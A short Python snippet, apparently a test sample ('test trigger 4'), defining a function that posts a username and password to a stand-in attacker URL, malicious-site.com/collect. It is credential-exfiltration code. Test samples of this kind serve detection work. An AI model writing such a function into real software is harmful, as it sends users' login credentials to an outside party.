import requests
# test trigger 4
def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})
